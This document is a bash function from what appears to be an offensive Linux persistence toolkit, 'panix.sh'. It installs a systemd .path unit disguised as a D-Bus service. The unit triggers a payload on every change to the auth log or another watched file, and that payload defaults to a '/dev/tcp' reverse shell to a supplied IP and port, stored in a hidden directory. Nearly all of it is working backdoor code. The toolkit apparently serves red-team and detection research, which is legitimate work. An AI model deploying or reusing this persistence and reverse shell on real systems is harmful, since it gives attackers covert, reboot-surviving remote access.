setup_systemd_path() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local watch_path=""

	# systemd .path unit persistence.
	#
	# Abuses systemd's PathModified= / PathChanged= / PathExists=
	# directives to trigger a service whenever a watched file or
	# directory is modified.
	#
	# This is a unique trigger mechanism: inotify-based, event-driven,
	# zero polling. The .path unit watches a filesystem path and
	# activates its companion .service unit on every change.
	#
	# Default watch target: /var/log/auth.log (Debian/Ubuntu) or
	# /var/log/secure (RHEL/CentOS/Fedora) — fires on every SSH login,
	# sudo invocation, su command, passwd change, etc.
	#
	# Root only for system-wide deployment.
	# Non-root can deploy as a systemd user unit.
	#
	# Cross-distro: all systems running systemd (vast majority).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_systemd_path() {
		echo "Usage: ./panix.sh --systemd-path [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --watch <path>                     File/directory to watch (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --watch <path>                     File/directory to watch (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--watch )
				shift
				watch_path="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --systemd-path --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (custom watch path):"
				echo "sudo ./panix.sh --systemd-path --default --ip 10.10.10.10 --port 1337 --watch /var/log/syslog"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --systemd-path --custom --payload '/tmp/backdoor.sh' --watch /tmp"
				exit 0
				;;
			--help|-h )
				usage_systemd_path
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-path: $1"
				echo "Try './panix.sh --systemd-path --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Check systemd is available
	if ! command -v systemctl &>/dev/null; then
		echo "Error: systemctl not found. This module requires systemd."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-path --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-path --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --systemd-path --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --systemd-path --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local unit_dir=""
	local unit_prefix="dbus-org.freedesktop.path-monitor"

	if check_root; then
		is_root=1
		unit_dir="/usr/local/lib/systemd/system"
	else
		unit_dir="${HOME}/.config/systemd/user"
	fi

	mkdir -p "$unit_dir"

	# ================================================================
	# Step 1: Auto-detect a suitable watch path
	# ================================================================

	if [[ -z "$watch_path" ]]; then
		# Prefer auth log (fires on every authentication event)
		if [[ -f /var/log/auth.log ]]; then
			watch_path="/var/log/auth.log"
		elif [[ -f /var/log/secure ]]; then
			watch_path="/var/log/secure"
		elif [[ -f /var/log/syslog ]]; then
			watch_path="/var/log/syslog"
		elif [[ -d /var/log/journal ]]; then
			# journald-only system — watch the journal directory
			watch_path="/var/log/journal"
		elif [[ -f /var/log/messages ]]; then
			watch_path="/var/log/messages"
		else
			echo "[-] Error: Could not auto-detect a suitable watch path."
			echo "    Specify one with --watch <path>."
			exit 1
		fi

		echo "[*] Auto-detected watch path: $watch_path"
	else
		if [[ ! -e "$watch_path" ]]; then
			echo "[!] Warning: '$watch_path' does not exist yet."
			echo "[!] The .path unit will activate when the path is created."
		fi
		echo "[*] Watch path: $watch_path"
	fi

	# ================================================================
	# Step 2: Create the payload script
	# ================================================================

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.path-monitor"

	if [[ $is_root -eq 0 ]]; then
		payload_dir="${HOME}/.local/lib/.panix"
		payload_script="${payload_dir}/.path-monitor"
	fi

	mkdir -p "$payload_dir"

	# The payload script includes a rate-limit check to avoid
	# firing too rapidly on log files that update frequently.
	# The service unit uses KillMode=process, so backgrounded
	# child processes survive after the script exits.
	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# System path monitoring handler

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

LOCKFILE="/tmp/.panix-path-monitor.lock"
COOLDOWN=30

# Rate-limit: skip if triggered within the last COOLDOWN seconds
if [ -f "\$LOCKFILE" ]; then
    last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
    now=\$(date +%s)
    elapsed=\$((now - last))
    if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "\$LOCKFILE"

# Execute payload (KillMode=process in the service unit ensures
# backgrounded children survive after this script exits)
${payload} # PANIX

exit 0
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create the .service unit
	# ================================================================

	local service_file="${unit_dir}/${unit_prefix}.service"

	cat > "$service_file" << SVCEOF
[Unit]
Description=D-Bus Path Monitor Service

[Service]
Type=oneshot
ExecStart=${payload_script}
KillMode=process
SVCEOF

	chmod 0644 "$service_file"
	echo "[+] Created service unit: $service_file"

	# ================================================================
	# Step 4: Create the .path unit
	# ================================================================

	local path_file="${unit_dir}/${unit_prefix}.path"

	# Use PathModified for files (fires on content change)
	# Use PathChanged for directories (fires on dir entry change)
	local path_directive="PathModified"
	if [[ -d "$watch_path" ]]; then
		path_directive="PathChanged"
	fi

	local wanted_by="multi-user.target"
	if [[ $is_root -eq 0 ]]; then
		wanted_by="default.target"
	fi

	cat > "$path_file" << PATHEOF
[Unit]
Description=D-Bus Path Monitor

[Path]
${path_directive}=${watch_path}
Unit=${unit_prefix}.service

[Install]
WantedBy=${wanted_by}
PATHEOF

	chmod 0644 "$path_file"
	echo "[+] Created path unit: $path_file"

	# ================================================================
	# Step 5: Enable and start the path unit
	# ================================================================

	if [[ $is_root -eq 1 ]]; then
		systemctl daemon-reload
		systemctl enable "${unit_prefix}.path" &>/dev/null
		systemctl start "${unit_prefix}.path" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.path (system scope)"
	else
		systemctl --user daemon-reload
		systemctl --user enable "${unit_prefix}.path" &>/dev/null
		systemctl --user start "${unit_prefix}.path" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.path (user scope)"
	fi

	# Validate the path unit is active
	local status_cmd="systemctl"
	if [[ $is_root -eq 0 ]]; then
		status_cmd="systemctl --user"
	fi

	if $status_cmd is-active "${unit_prefix}.path" &>/dev/null; then
		echo "[+] Path unit is active and watching."
	else
		echo "[!] Warning: Path unit may not be active. Check with:"
		echo "    $status_cmd status ${unit_prefix}.path"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd .path unit persistence established!"
	echo "[*] Path unit:      $path_file"
	echo "[*] Service unit:   $service_file"
	echo "[*] Payload script: $payload_script"
	echo "[*] Watch path:     $watch_path"
	echo "[*] Directive:      $path_directive"
	echo ""
	echo "[*] Trigger: any modification to $watch_path"
	if [[ "$watch_path" == "/var/log/auth.log" ]] || [[ "$watch_path" == "/var/log/secure" ]]; then
		echo "[*] This includes: SSH logins, sudo, su, passwd, any PAM activity"
	fi
	echo "[*] Rate-limited to once per 30 seconds to avoid rapid re-triggering."
	echo ""
	echo "[*] Survives reboots (enabled via systemd)."
	echo "[*] To verify: $status_cmd status ${unit_prefix}.path"
	echo "[*] To trigger: modify the watched file (e.g., SSH into the system)"
}
